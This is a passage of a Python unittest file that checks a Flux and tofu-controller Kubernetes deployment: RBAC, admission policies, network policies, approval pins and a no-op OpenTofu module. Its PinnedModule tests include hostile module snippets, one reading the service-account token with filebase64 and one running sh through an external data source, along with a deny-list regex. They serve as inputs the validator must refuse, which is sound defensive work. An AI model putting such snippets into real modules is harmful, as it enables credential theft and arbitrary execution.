    parent = ROOT / CLUSTER / "flux-system"
    system, = load(parent / "kustomization.yaml")
    problems += closed(CLUSTER + "flux-system/kustomization.yaml", system, ("apiVersion", "kind", "resources", "patches"))
    if system["resources"] != ["gotk-components.yaml", "gotk-sync.yaml"]:
        problems.append(CLUSTER + "flux-system/kustomization.yaml: its resources are %s" % system["resources"])
    # A patch there edits what the parent unit applies, the parent unit itself included: only these two, exactly.
    if system.get("patches") != FLUX_SYSTEM_PATCHES:
        problems.append(CLUSTER + "flux-system/kustomization.yaml: its patches are %s" % system.get("patches"))
    sync = load(ROOT / SYNC)
    # Another branch would be another main. An `include` would lay the files of another repository over the ones checked here.
    for kind, free, pinned in (
            ("GitRepository", ("interval", "url"), {"ref": {"branch": "main"}}),
            ("Kustomization", ("interval",), {"path": "./" + CLUSTER.rstrip("/"), "prune": True,
                                              "sourceRef": {"kind": "GitRepository", "name": "flux-system"}})):
        spec = one(sync, kind)["spec"]
        problems += closed("%s: the parent %s" % (SYNC, kind), spec, (*free, *pinned))
        problems += ["%s: the parent %s: its %s is %s" % (SYNC, kind, field, spec.get(field))
                     for field, value in pinned.items() if spec.get(field) != value]
    return problems


def is_yaml(name):
    return name.lower().endswith((".yaml", ".yml", ".json")) or posixpath.basename(name) in KUSTOMIZATIONS


def kustomize(directory):
    """What `kustomize build` makes of a unit, or None without the tool. TOFU_CONTROLLER_KUSTOMIZE=docker takes
    manifest-lint's pinned image and never answers None (.gitea/workflows/manifests.yaml)."""
    if os.environ.get("TOFU_CONTROLLER_KUSTOMIZE") == "docker":
        image, = re.findall(r'^KUSTOMIZE_IMAGE="(.*)"$', (REPO / "scripts/manifest-lint.sh").read_text(encoding="utf-8"), re.M)
        command = ["docker", "run", "--rm", "--network", "none", "-v", "%s:/unit:ro" % directory, image, "build", "/unit"]
    elif shutil.which("kustomize"):
        command = ["kustomize", "build", str(directory)]
    else:
        return None
    done = subprocess.run(command, capture_output=True, timeout=300)
    assert done.returncode == 0, "%s: kustomize build failed: %s" % (directory.name, done.stderr.decode())
    return list(parse(done.stdout.decode()))


def build_problems(directory, built):
    read, built = ({identity(o): o for o in objects} for objects in (tree(directory), built))
    return ["%s: the build changes, adds or drops %s, and the checks read the file" % (directory.name, i)
            for i in sorted({*read, *built}, key=str) if read.get(i) != built.get(i)]


def approval_ok(approve, pin):
    """'' or exactly the id of a set pin. The controller itself accepts `auto`, `disable` and ANY PREFIX of the id."""
    if approve == "":
        return True
    return pin != UNSET and approve == "plan-main-" + pin[:10]


def generation_problems(repo, approve, flag):
    """Why the passphrase Job may not run with this MAY_GENERATE. An approval makes the first state that counts, so it
    closes generation, and FOR GOOD: `yes` is refused when any commit behind HEAD has said `no`, so taking the approval
    back by reverting its commit does not reopen it. A clone that cannot prove that fails."""
    if flag == "no":
        return []
    if flag != "yes":
        return ["MAY_GENERATE is %r, neither yes nor no" % flag]
    if approve:
        return ["an approval is open and generation is not closed"]
    shallow = git(repo, "rev-parse", "--is-shallow-repository")
    closed = git(repo, "log", "--full-history", "--format=%H", "-G", "^ *MAY_GENERATE=no$", "HEAD", "--", JOB_PATH)
    if shallow.stdout.strip() != b"false" or closed.returncode:
        return ["the full history is needed to know that generation was never closed"]
    if closed.stdout.strip():
        return ["generation was closed before, and stays closed: %s" % closed.stdout.decode().split()]
    return []


def module_problems(files):
    """Why these files (name -> text) are not the no-op module: one main.tf, a `terraform` and an `output` block, and a
    literal for the output's value. The same rule for the working tree and for the commit the cluster executes."""
    if set(files) != {"main.tf"}:
        return ["the module is %s, not main.tf alone" % sorted(files)]
    code = "\n".join(line.split("#", 1)[0] for line in files["main.tf"].splitlines())
    problems = []
    blocks = re.findall(r"^\s*(\w+)[^=\n]*\{", code, re.M)  # HCL opens a block on its header's line, at any indentation
    if blocks != ["terraform", "output"] or re.findall(r"^(\w+)", code, re.M) != ["terraform", "output"]:
        problems.append("blocks other than terraform and output: %s" % blocks)
    if not re.fullmatch(r'"\w+"', (re.findall(r"^\s*value\s*=\s*(.*?)\s*$", code, re.M) or [""])[0]):
        problems.append("the output is not a literal")
    if re.search(r"required_providers|backend|provisioner|file\(|templatefile|http|/\*|<<|\$\{|%\{", code):
        problems.append("a provider, a backend, a function, an interpolation, a heredoc or a block comment")
    return problems


def git(repo, *args, **how):
    # safe.directory: CI may run as another user than the owner of the clone. Reading only.
    return subprocess.run(["git", "-c", "safe.directory=*", "-C", str(repo), *args], capture_output=True, **how,
                          env={k: v for k, v in os.environ.items() if not k.startswith("GIT_")})


def pin_problems(repo, pin, approve, tested):
    """Why the module at the pin is not one the cluster may execute. The runner gets the PINNED tree, so checking the
    working tree alone says nothing about it. A commit that this clone lacks is a problem, never a skip."""
    if pin == UNSET:
        return []
    listing = git(repo, "ls-tree", "-r", "-z", pin, "--", MODULE_PATH + "/")
    if listing.returncode:
        return ["commit %s is not in this clone (full history needed): %s" % (pin, listing.stderr.decode().strip())]
    files = {}
    for entry in filter(None, listing.stdout.decode().split("\0")):
        (mode, _, blob), path = entry.split("\t")[0].split(), entry.split("\t")[1]
        if mode != "100644":
            return ["%s at the pin has mode %s, not a plain file" % (path, mode)]
        files[path.removeprefix(MODULE_PATH + "/")] = git(repo, "cat-file", "blob", blob).stdout.decode()
    problems = ["at the pin: " + p for p in module_problems(files)]
    if approve and files != tested:
        problems.append("an approval is open for a module that differs from the one on this branch")
    return problems


def working_module():
    return {p.name: p.read_text(encoding="utf-8") for p in MODULE.iterdir() if not p.name.startswith(".terraform")}


class Check(unittest.TestCase):
    maxDiff = None  # a refusal names what it found, however large the object


class FluxUnits(Check):
    def setUp(self):
        self.controller, self.proof = unit("tofu-controller"), unit("tofu-controller-proof")
        objects = tree(PROOF)
        self.pin = one(objects, "GitRepository")["spec"]["ref"]["commit"]
        self.approve = one(objects, "Terraform")["spec"]["approvePlan"]

    def test_paths_and_order(self):
        self.assertEqual(ROOT / self.controller["path"], TREE)
        self.assertEqual(ROOT / self.proof["path"], PROOF)
        for spec in (self.controller, self.proof):
            self.assertEqual(spec["sourceRef"], {"kind": "GitRepository", "name": "flux-system"})  # this repository's main
            self.assertIs(spec["prune"], True)
        self.assertIs(self.controller["wait"], True)  # the proof needs the CRD
        self.assertIs(self.proof["wait"], False)  # a plan waiting for approval is not Ready
        self.assertEqual(self.proof["dependsOn"], [{"name": "tofu-controller"}, {"name": "external-secrets"}])

    def test_nothing_runs_until_the_pin_is_set(self):
        self.assertRegex(self.pin, r"^[0-9a-f]{40}$")
        if self.pin == UNSET:
            self.assertIs(self.proof.get("suspend"), True, "the proof is unsuspended without a source pin")
        if not self.proof.get("suspend"):
            self.assertFalse(self.controller.get("suspend"), "the proof runs without its controller")

    def test_approval_is_empty_or_the_exact_id(self):
        self.assertTrue(approval_ok(self.approve, self.pin), "approvePlan %r for pin %s" % (self.approve, self.pin))

    def test_the_approval_rule_itself(self):
        pin = "0123456789abcdef0123456789abcdef01234567"
        self.assertTrue(approval_ok("plan-main-0123456789", pin))
        for bad in ("auto", "disable", "plan", "plan-main-", "plan-main-0123", "plan-main-0123456789a",
                    "plan-main-ffffffffff", None):
            self.assertFalse(approval_ok(bad, pin), bad)
        self.assertFalse(approval_ok("plan-main-0000000000", UNSET))

    def test_the_module_that_runs_is_a_tested_one(self):
        self.assertEqual(pin_problems(REPO, self.pin, self.approve, working_module()), [])


class Repository(unittest.TestCase):
    """A throwaway repository, for the rules that read history."""

    def setUp(self):
        self.repo = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.repo, ignore_errors=True)
        self.run_git("init", "-q")

    def run_git(self, *args):
        done = git(self.repo, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false",
                   "-c", "core.autocrlf=false", *args)
        self.assertEqual(done.returncode, 0, done.stderr)
        return done.stdout.decode().strip()


class ClosedGeneration(Repository):
    """The rule of test_generation_closes_with_the_first_approval, over the life of the unit."""

    def commit(self, flag):
        job = self.repo / JOB_PATH
        job.parent.mkdir(parents=True, exist_ok=True)
        job.write_bytes(("data:\n  provision.sh: |\n    # `yes`, then MAY_GENERATE=no for good\n"
                         "    MAY_GENERATE=%s\n" % flag).encode())
        self.run_git("add", "-A")
        self.run_git("commit", "-q", "--allow-empty", "-m", flag)

    def test_closing_is_one_way(self):
        approval = "plan-main-0123456789"
        self.commit("yes")
        self.assertEqual(generation_problems(self.repo, "", "yes"), [])
        self.assertIn("not closed", generation_problems(self.repo, approval, "yes")[0])
        self.commit("no")  # the approval
        self.assertEqual(generation_problems(self.repo, approval, "no"), [])
        self.assertEqual(generation_problems(self.repo, "", "no"), [])  # cleared as the runbook says
        self.assertIn("stays closed", generation_problems(self.repo, "", "yes")[0])  # an edit not committed yet
        self.run_git("revert", "--no-edit", "HEAD")  # cleared by reverting the whole approval commit
        self.assertIn("MAY_GENERATE=yes", (self.repo / JOB_PATH).read_text(encoding="utf-8"))
        self.assertIn("stays closed", generation_problems(self.repo, "", "yes")[0])

    def test_a_close_that_came_by_a_merge_counts(self):
        self.commit("yes")
        trunk = self.run_git("rev-parse", "--abbrev-ref", "HEAD")
        self.run_git("checkout", "-q", "-b", "approval")
        self.commit("no")
        self.run_git("checkout", "-q", trunk)
        self.run_git("merge", "-q", "--no-ff", "-m", "merge", "approval")
        self.run_git("revert", "--no-edit", "-m", "1", "HEAD")
        self.assertIn("stays closed", generation_problems(self.repo, "", "yes")[0])

    def test_a_clone_without_the_history_proves_nothing(self):
        self.commit("yes")
        self.commit("no")
        self.commit("yes")
        shallow = self.repo / "shallow"
        self.run_git("clone", "-q", "--depth=1", self.repo.as_uri(), str(shallow))
        self.assertIn("full history", generation_problems(shallow, "", "yes")[0])
        self.assertEqual(generation_problems(shallow, "", "no"), [])

    def test_only_yes_and_no(self):
        self.commit("yes")
        for flag in ("", "true", '"yes"', "YES"):
            self.assertIn("neither", generation_problems(self.repo, "", flag)[0])


class PinnedModule(Repository):
    """The rule of test_the_module_that_runs_is_a_tested_one, in a repository of its own: main moves on after the pin."""

    good = 'terraform {\n  required_version = ">= 1.7.0"\n}\n\noutput "proof" {\n  value = "noop"\n}\n'

    def setUp(self):
        super().setUp()
        self.module = self.repo / MODULE_PATH
        self.module.mkdir(parents=True)
        self.pin = self.commit(self.good)

    def commit(self, main_tf, **others):
        for name, text in {"main.tf": main_tf, **{k.replace("_", "."): v for k, v in others.items()}}.items():
            (self.module / name).write_bytes(text.encode())
        self.run_git("add", "-A")
        self.run_git("commit", "-q", "--allow-empty", "-m", "x")
        return self.run_git("rev-parse", "HEAD")

    def problems(self, pin, approve="", tested=None):
        return pin_problems(self.repo, pin, approve, tested or {"main.tf": self.good})

    def test_a_good_pin(self):
        self.assertEqual(self.problems(self.pin), [])
        self.assertEqual(self.problems(self.pin, "plan-main-" + self.pin[:10]), [])
        self.assertEqual(self.problems(UNSET), [])

    def test_a_pin_whose_module_does_something_is_refused_whatever_the_branch_has(self):
        literal = 'value = "noop"'
        self.assertIn(literal, self.good)
        for bad in (self.good + 'resource "terraform_data" "x" {}\n',
                    self.good + '  resource "terraform_data" "x" {}\n',
                    self.good + 'module "x" {\n  source = "./x"\n}\n',
                    self.good + 'data "external" "x" {\n  program = ["sh"]\n}\n',
                    self.good + '/*\n*/ resource "terraform_data" "x" {}\n',
                    self.good.replace(literal, 'value = filebase64("/var/run/secrets/kubernetes.io/serviceaccount/token")'),
                    self.good.replace(literal, 'value = "${path.module}"')):
            self.assertNotEqual(self.problems(self.commit(bad)), [], bad[-120:])
        self.assertNotEqual(self.problems(self.commit(self.good, more_tf="")), [])

    def test_an_approval_needs_the_pin_and_the_branch_to_agree(self):
        moved_on = {"main.tf": self.good.replace('"noop"', '"noop2"')}
        self.assertEqual(module_problems(moved_on), [])
        self.assertEqual(self.problems(self.pin, "", moved_on), [])  # the module may change on main without a new pin
        self.assertNotEqual(self.problems(self.pin, "plan-main-" + self.pin[:10], moved_on), [])

    def test_a_missing_commit_or_directory_is_refused(self):
        self.assertIn("full history", self.problems("1" * 40)[0])
        (self.module / "main.tf").unlink()
        self.run_git("add", "-A")
        self.run_git("commit", "-q", "-m", "x")
        self.assertNotEqual(self.problems(self.run_git("rev-parse", "HEAD")), [])

    def test_ci_has_the_history(self):
        workflow = yaml.safe_load((REPO / ".gitea/workflows/script-tests.yaml").read_text(encoding="utf-8"))
        checkout, = (s for s in workflow["jobs"]["tests"]["steps"] if s.get("uses", "").startswith("actions/checkout@"))
        self.assertEqual(checkout["with"], {"fetch-depth": 0})


class Applied(Check):
    def test_every_file_object_and_field_is_one_a_check_reads(self):
        self.assertEqual("\n".join(shape_problems()), "")

    def test_nothing_outside_the_two_units_reaches_into_them(self):
        self.assertEqual("\n".join(outside_problems()), "")


class Controller(Check):
    def setUp(self):
        self.objects = tree(TREE)
        self.values = one(self.objects, "HelmRelease")["spec"]["values"]

    def test_everything_is_pulled_by_digest_through_the_mirror(self):
        chart = one(self.objects, "OCIRepository")["spec"]
        self.assertRegex(chart["ref"]["digest"], r"^sha256:[0-9a-f]{64}$")
        self.assertEqual(chart["ref"], {"tag": VERSION[1:], "digest": chart["ref"]["digest"]})
        self.assertEqual(chart["layerSelector"], {"mediaType": "application/vnd.cncf.helm.chart.content.v1.tar+gzip",
                                                  "operation": "copy"})
        self.assertEqual(one(self.objects, "HelmRelease")["spec"]["chartRef"],
                         {"kind": "OCIRepository", "name": "tofu-controller-chart"})
        used = [chart["url"].removeprefix("oci://")]
        for image in (self.values["image"], self.values["runner"]["image"]):
            # One version for the controller and the runner: upstream supports no other pairing.
            self.assertRegex(image["tag"], "^" + re.escape(VERSION) + r"@sha256:[0-9a-f]{64}$")
            self.assertEqual(set(image), {"repository", "tag"})
            used.append(image["repository"])
        self.assertTrue(all(u.startswith(MIRROR) for u in used), used)
        ghcr, = (r for r in decoded(_render_config())[0]["extensions"]["sync"]["registries"]
                 if r["urls"] == ["https://ghcr.io"])
        # By exact name. The entry's whole content is pinned in test_registry_zot_sync_allowlist.py.
        self.assertEqual({c["prefix"] for c in ghcr["content"] if c["prefix"].startswith(("flux-iac", "*"))},
                         {u.removeprefix(MIRROR) for u in used})
        self.assertEqual((ghcr["onDemand"], ghcr["tlsVerify"]), (True, True))

    def test_values_keep_the_controller_in_its_namespace(self):
        # The whole of them: any other value of the chart (extraEnv, volumes, nodeSelector, ...) is a review decision.
        v = self.values
        self.assertEqual(v, {
            "watchAllNamespaces": False, "allowCrossNamespaceRefs": False, "rbac": {"create": False},
            "runner": {"image": v["runner"]["image"], "serviceAccount": {
                "create": False, "allowedNamespaces": [], "namespacedRoleBindings": True}},
            "image": v["image"], "replicaCount": 1, "concurrency": 1, "allowBreakTheGlass": False,
            "branchPlanner": {"enabled": False}, "awsPackage": {"install": False}, "metrics": {"enabled": False},
            "eventsAddress": "", "resources": v["resources"]})
        self.assertEqual(set(v["resources"]["limits"]), {"cpu", "memory"})
        spec = one(self.objects, "HelmRelease")["spec"]
        self.assertEqual((spec["install"], spec["upgrade"]), ({"crds": "CreateReplace"}, {"crds": "CreateReplace"}))

    def test_it_watches_the_workspace_namespace(self):
        # The chart always renders RUNTIME_NAMESPACE as the pod's own namespace. `test` stops the release, rather than
        # overwriting another variable, if a new chart moves it. extraEnv would render a second variable of that name.
        # Nothing else may be rendered over the chart: `images` beside `patches` would replace the pinned controller.
        renderers = one(self.objects, "HelmRelease")["spec"]["postRenderers"]
        patch = renderers[0]["kustomize"]["patches"][0]
        self.assertEqual(renderers, [{"kustomize": {"patches": [
            {"target": {"kind": "Deployment", "name": NS}, "patch": patch["patch"]}]}}])
        env = "/spec/template/spec/containers/0/env/0"
        self.assertEqual(yaml.safe_load(patch["patch"]), [
            {"op": "test", "path": env + "/name", "value": "RUNTIME_NAMESPACE"},
            {"op": "replace", "path": env, "value": {"name": "RUNTIME_NAMESPACE", "value": WORK}}])

    def test_authority_is_three_namespaced_roles(self):
        everything = self.objects + tree(PROOF)
        self.assertEqual([o["metadata"]["name"] for o in everything if o["kind"].startswith("ClusterRole")], [])
        roles = {(o["metadata"]["namespace"], o["metadata"]["name"]): o for o in everything if o["kind"] == "Role"}
        bindings = [o for o in everything if o["kind"] == "RoleBinding"]
        self.assertEqual(set(roles), {(NS, "tofu-controller"), (WORK, "tofu-controller"), (WORK, "tf-runner")})
        self.assertEqual(sum(o["kind"] == "Role" for o in everything), 3)
        self.assertEqual({(b["metadata"]["namespace"], b["roleRef"]["kind"], b["roleRef"]["name"]) for b in bindings},
                         {(ns, "Role", name) for ns, name in roles})
        self.assertEqual(len(bindings), 3)
        home = {"tofu-controller": NS, "tf-runner": WORK}  # the namespace of each account
        for b in bindings:
            name = b["roleRef"]["name"]
            self.assertEqual(b["subjects"], [{"kind": "ServiceAccount", "name": name, "namespace": home[name]}])
        for role in roles.values():
            for rule in role["rules"]:
                self.assertNotIn("*", rule["verbs"] + rule["resources"] + rule["apiGroups"])
                self.assertFalse({"impersonate", "bind", "escalate"} & set(rule["verbs"]))
        # Module code can neither approve a plan, start a pod nor mint a token.
        self.assertEqual({r for rule in roles[WORK, "tf-runner"]["rules"] for r in rule["resources"]},
                         {"secrets", "configmaps", "leases"})
        # In its own namespace the controller has a lease and events: nobody reads or writes a Secret there.
        self.assertEqual({r for rule in roles[NS, "tofu-controller"]["rules"] for r in rule["resources"]},
                         {"leases", "events"})

    def test_every_right_is_a_listed_one(self):
        def granted(namespace, name):
            rights = {}
            for rule in one(self.objects, "Role", name, namespace)["rules"]:
                for what in ((g or "core") + "/" + r for g in rule["apiGroups"] for r in rule["resources"]):
                    rights.setdefault(" ".join([what, *rule.get("resourceNames", ())]), []).extend(rule["verbs"])
            return {what: " ".join(verbs) for what, verbs in rights.items()}

        events = {"core/events": "create patch", "events.k8s.io/events": "create patch"}
        lease = "coordination.k8s.io/leases"
        self.assertEqual(granted(NS, "tofu-controller"), {
            lease: "create", lease + " 1953de50.contrib.fluxcd.io": "get update", **events})
        self.assertEqual(granted(WORK, "tofu-controller"), {
            "infra.contrib.fluxcd.io/terraforms": "get list watch update patch",
            "infra.contrib.fluxcd.io/terraforms/status": "get update patch",
            "infra.contrib.fluxcd.io/terraforms/finalizers": "update patch",
            **{"source.toolkit.fluxcd.io/" + kind: "get list watch" for kind in ("gitrepositories", "ocirepositories", "buckets")},
            "core/secrets": "get list watch create delete", "core/configmaps": "get list watch",
            "core/pods": "get list watch create delete", **events})
        state, plan = "tfstate-default-noop-proof", "tfplan-default-noop-proof"
        self.assertEqual(granted(WORK, "tf-runner"), {
            "core/secrets": "get list create", "core/configmaps": "get list create", "core/secrets " + state: "update",
            "core/secrets " + plan: "delete", "core/configmaps " + plan: "delete",
            lease: "create", lease + " lock-" + state: "get update"})

    def test_whoever_can_approve_is_out_of_the_runners_reach(self):
        # The indirect path: `create` on Secrets in a namespace is a token for EVERY ServiceAccount of it (type
        # kubernetes.io/service-account-token). So no account that may patch a Terraform object, start a pod or write
        # another Secret may live where module code may create one.
        everything = self.objects + tree(PROOF)
        roles = {(o["metadata"]["namespace"], o["metadata"]["name"]): o for o in everything if o["kind"] == "Role"}

        def rights(verb, resource):
            return {(b["metadata"]["namespace"], s["namespace"], s["name"]) for b in everything if b["kind"] == "RoleBinding"
                    for s in b["subjects"] for rule in roles[b["metadata"]["namespace"], b["roleRef"]["name"]]["rules"]
                    if verb in rule["verbs"] and resource in rule["resources"]}

        reach = {where for where, _, name in rights("create", "secrets") if name == "tf-runner"}
        self.assertEqual(reach, {WORK})
        for verb, resource in (("patch", "terraforms"), ("create", "pods"), ("delete", "pods")):
            self.assertEqual({(ns, name) for _, ns, name in rights(verb, resource)}, {(NS, "tofu-controller")})
        accounts = {o["metadata"]["name"] for o in everything
                    if o["kind"] == "ServiceAccount" and o["metadata"]["namespace"] in reach}
        self.assertEqual(accounts, {"tf-runner", "tofu-controller-state-eso"})

    def test_the_runner_writes_one_workspace_by_name(self):
        tf = one(tree(PROOF), "Terraform")
        state = "tfstate-default-" + tf["spec"]["backendConfig"]["secretSuffix"]
        plan = "tfplan-default-" + tf["metadata"]["name"]
        lock = "lock-" + state
        named, unnamed = set(), set()
        for rule in one(self.objects, "Role", "tf-runner", WORK)["rules"]:
            for resource in rule["resources"]:
                for verb in rule["verbs"]:
                    names = rule.get("resourceNames")
                    (named if names else unnamed).add((resource, verb, *(names or ())))
        self.assertEqual(named, {("secrets", "update", state), ("secrets", "delete", plan), ("configmaps", "delete", plan),
                                 ("leases", "get", lock), ("leases", "update", lock)})
        # RBAC can narrow neither of these by name. `create` is narrowed by the admission rule; reading is the residual.
        self.assertEqual(unnamed, {(r, v) for r in ("secrets", "configmaps") for v in ("get", "list", "create")}
                         | {("leases", "create")})
        policy = one(self.objects, "ValidatingAdmissionPolicy", "tofu-controller-proof-creates")
        self.assertEqual(one(self.objects, "ValidatingAdmissionPolicyBinding", policy["metadata"]["name"])["spec"],
                         {"policyName": policy["metadata"]["name"], "validationActions": ["Deny"]})
        self.assertEqual(policy["spec"]["failurePolicy"], "Fail")
        self.assertEqual(policy["spec"]["matchConstraints"], {
            "namespaceSelector": {"matchLabels": {"kubernetes.io/metadata.name": WORK}},
            "resourceRules": [
                {"apiGroups": [""], "apiVersions": ["*"], "operations": ["CREATE"], "resources": ["secrets", "configmaps"]},
                {"apiGroups": ["coordination.k8s.io"], "apiVersions": ["*"], "operations": ["CREATE"],
                 "resources": ["leases"]}]})
        self.assertFalse({"matchConditions", "paramKind"} & set(policy["spec"]))  # nothing that exempts a request
        tokens, names = (re.sub(r"\s+", " ", v["expression"]) for v in policy["spec"]["validations"])
        self.assertEqual(tokens, "request.resource.resource != 'secrets' || !has(object.type) || "
                                 "object.type != 'kubernetes.io/service-account-token'")
        self.assertEqual(names, "request.userInfo.username != 'system:serviceaccount:%s:tf-runner' || "
                                "object.metadata.name in { 'secrets': ['%s', '%s'], 'configmaps': ['%s'], 'leases': ['%s'] }"
                                "[request.resource.resource]" % (WORK, state, plan, plan, lock))

    def test_only_flux_writes_what_decides_an_apply(self):
        # Condition 7. What the API server makes of it is measured (scripts/relay_agent_guards_measure.py, `first_applier`).
        policy = one(self.objects, "ValidatingAdmissionPolicy", "tofu-controller-proof-approval")
        self.assertEqual(one(self.objects, "ValidatingAdmissionPolicyBinding", policy["metadata"]["name"])["spec"],
                         {"policyName": policy["metadata"]["name"], "validationActions": ["Deny"]})
        self.assertEqual(policy["spec"]["failurePolicy"], "Fail")
        self.assertEqual(policy["spec"]["matchConstraints"], {
            "namespaceSelector": {"matchLabels": {"kubernetes.io/metadata.name": WORK}},
            "resourceRules": [{"apiGroups": ["infra.contrib.fluxcd.io"], "apiVersions": ["*"], "operations": ["CREATE", "UPDATE"],
                               "resources": ["terraforms"]}]})  # not `status`, which the controller writes all the time
        self.assertEqual([{**v, "expression": re.sub(r"\s+", " ", v["expression"])} for v in policy["spec"]["variables"]], [{
            "name": "same", "expression":  # as it was, or as it was and stopped
            "request.operation == 'UPDATE' && "
            "object.spec.all(k, (k in oldObject.spec && object.spec[k] == oldObject.spec[k]) || "
            "(k == 'suspend' && object.spec[k] == true)) && "
            "oldObject.spec.all(k, k in object.spec || (k == 'suspend' && oldObject.spec[k] == false))"}])
        self.assertEqual([re.sub(r"\s+", " ", v["expression"]) for v in policy["spec"]["validations"]], [
            "request.userInfo.username == 'system:serviceaccount:flux-system:kustomize-controller' || variables.same",
            "!has(object.spec.approvePlan) || object.spec.approvePlan.matches('^(|plan-main-[0-9a-f]{10})$')",
            "request.operation == 'UPDATE' || !has(object.spec.approvePlan) || object.spec.approvePlan == ''",
            "(!has(object.spec.force) || object.spec.force == false) && "
            "(!has(object.spec.destroyResourcesOnDeletion) || object.spec.destroyResourcesOnDeletion == false)",
            "!has(object.spec.breakTheGlass) || object.spec.breakTheGlass == false",
            "!has(object.spec.sourceRef.namespace) || object.spec.sourceRef.namespace == object.metadata.namespace"])
        # The unit that brings the rule is Ready before the one that brings the first Terraform object starts.
        self.assertIn({"name": NS}, unit(WORK)["dependsOn"])
        self.assertIs(unit(NS)["wait"], True)

    def test_the_controller_never_updates_a_secret(self):
        # v0.17.0 keeps its CA in memory and creates each runner mTLS Secret once, immutable (mtls/rotator.go).
        verbs = [r["verbs"] for r in one(self.objects, "Role", "tofu-controller", WORK)["rules"] if "secrets" in r["resources"]]
        self.assertEqual(verbs, [["get", "list", "watch", "create", "delete"]])

    def test_namespaces_are_restricted_and_the_state_survives_the_unit(self):
        for name in (NS, WORK):
            meta = one(self.objects, "Namespace", name)["metadata"]
            self.assertEqual(meta["labels"]["pod-security.kubernetes.io/enforce"], "restricted")
        self.assertEqual(sum(o["kind"] == "Namespace" for o in self.objects), 2)
        meta = one(self.objects, "Namespace", WORK)["metadata"]
        self.assertEqual(meta["annotations"]["kustomize.toolkit.fluxcd.io/prune"], "disabled")

    def test_the_workspace_namespace_holds_no_other_secret(self):
        # The runner can LIST the Secrets of this namespace, so what makes one there is a closed list: the ExternalSecret
        # of the passphrase, which the runner is handed anyway. No Certificate: it would bring a key of the estate's CA.
        makers = {"Secret", "ExternalSecret", "Certificate", "HelmRelease", "SealedSecret", "PushSecret"}
        self.assertEqual([(o["kind"], o["metadata"]["name"]) for o in self.objects + tree(PROOF)
                          if o["kind"] in makers and o["metadata"].get("namespace") == WORK],
                         [("ExternalSecret", "tofu-controller-state-encryption")])

    def test_no_workspace_in_the_controller_unit(self):
        self.assertFalse([o for o in self.objects if o["kind"] == "Terraform"])


class Network(Check):
    def setUp(self):
        self.objects = tree(TREE)

    def policy(self, name, namespace=NS):
        return one(self.objects, "NetworkPolicy", name, namespace)["spec"]

    def test_default_deny(self):
        for namespace in (NS, WORK):
            self.assertEqual(self.policy("default-deny", namespace),
                             {"podSelector": {}, "policyTypes": ["Ingress", "Egress"]})

    def test_exact_flows(self):
        def ns(name):
            return {"matchLabels": {"kubernetes.io/metadata.name": name}}

        dns = {"to": [{"namespaceSelector": ns("kube-system"),
                       "podSelector": {"matchLabels": {"k8s-app": "kube-dns"}}}],
               "ports": [{"port": 53, "protocol": "UDP"}, {"port": 53, "protocol": "TCP"}]}
        controller = self.policy("tofu-controller")
        self.assertEqual(controller["podSelector"]["matchLabels"], CONTROLLER)
        self.assertEqual(controller["policyTypes"], ["Egress"])
        self.assertEqual(controller["egress"], [
            {"to": [{"namespaceSelector": ns("flux-system"),
                     "podSelector": {"matchLabels": {"app": "source-controller"}}}],
             "ports": [{"port": 9090, "protocol": "TCP"}]},
            {"to": [{"namespaceSelector": ns(WORK), "podSelector": {"matchLabels": RUNNER}}],
             "ports": [{"port": 30000, "protocol": "TCP"}]},
            dns])
        runner = self.policy("tf-runner", WORK)
        self.assertEqual(runner["podSelector"]["matchLabels"], RUNNER)
        self.assertEqual(runner["policyTypes"], ["Ingress", "Egress"])
        self.assertEqual(runner["ingress"], [
            {"from": [{"namespaceSelector": ns(NS), "podSelector": {"matchLabels": CONTROLLER}}],
             "ports": [{"port": 30000, "protocol": "TCP"}]}])
        self.assertEqual(runner["egress"], [dns])  # no internet, no Proxmox, no OpenBao
        artifacts = self.policy("allow-tofu-controller-artifacts", "flux-system")
        self.assertEqual(artifacts, {
            "podSelector": {"matchLabels": {"app": "source-controller"}}, "policyTypes": ["Ingress"],
            "ingress": [{"from": [{"namespaceSelector": ns(NS), "podSelector": {"matchLabels": CONTROLLER}}],
                         "ports": [{"port": 9090, "protocol": "TCP"}]}]})
        for namespace, pod in ((NS, CONTROLLER), (WORK, RUNNER)):
            api = one(self.objects, "CiliumNetworkPolicy", namespace=namespace)["spec"]
            self.assertEqual(api, {"endpointSelector": {"matchLabels": pod}, "egress": [
                {"toEntities": ["kube-apiserver"], "toPorts": [{"ports": [
                    {"port": "443", "protocol": "TCP"}, {"port": "6443", "protocol": "TCP"}]}]}]})

    def test_no_other_policy(self):
        # Allow rules add up, so one more policy in either unit would open what the exact flows above deny.
        found = sorted((o["metadata"]["namespace"], o["metadata"]["name"]) for o in self.objects + tree(PROOF)
                       if o["kind"].endswith("NetworkPolicy"))
        self.assertEqual(found, [("flux-system", "allow-tofu-controller-artifacts"), (NS, "default-deny"),
                                 (NS, "kube-apiserver-egress"), (NS, "tofu-controller"), (WORK, "default-deny"),
                                 (WORK, "kube-apiserver-egress"), (WORK, "tf-runner")])


class Proof(Check):
    def setUp(self):
        self.objects = tree(PROOF)

    def test_source_is_merged_main_at_one_commit_without_a_credential(self):
        self.assertEqual(one(self.objects, "GitRepository")["metadata"]["namespace"], WORK)
        spec = one(self.objects, "GitRepository")["spec"]
        sync = one(load(APPS / "clusters/ai/flux-system/gotk-sync.yaml"), "GitRepository")["spec"]
        self.assertEqual(spec["url"], sync["url"])
        self.assertEqual(set(spec["ref"]), {"branch", "commit"})
        self.assertEqual(spec["ref"]["branch"], "main")
        self.assertNotIn("secretRef", spec)
        self.assertEqual(spec["ignore"].split(), ["/*", "!/kubernetes", "/kubernetes/*", "!/kubernetes/infra",
                                                  "/kubernetes/infra/*", "!/kubernetes/infra/tofu-controller-proof"])

    def test_terraform_object(self):
        tf = one(self.objects, "Terraform")
        spec = tf["spec"]
        self.assertEqual((tf["metadata"]["name"], tf["metadata"]["namespace"]), ("noop-proof", WORK))
        # A closed set: no force, destroy, breakTheGlass, varsFrom, vars, writeOutputsToSecret, cliConfigSecretRef, webhooks.
        self.assertIn(spec["suspend"], (True, False))  # always written out: it is the durable stop (runbook, "Stop it")
        self.assertEqual(set(spec), {"approvePlan", "suspend", "interval", "retryInterval", "sourceRef", "path", "storeReadablePlan",
                                     "destroyResourcesOnDeletion", "backendConfig", "serviceAccountName",
                                     "runnerPodTemplate"})
        self.assertEqual(ROOT / spec["path"], MODULE)
        self.assertEqual(spec["sourceRef"], {"kind": "GitRepository", "name": "noop-proof"})
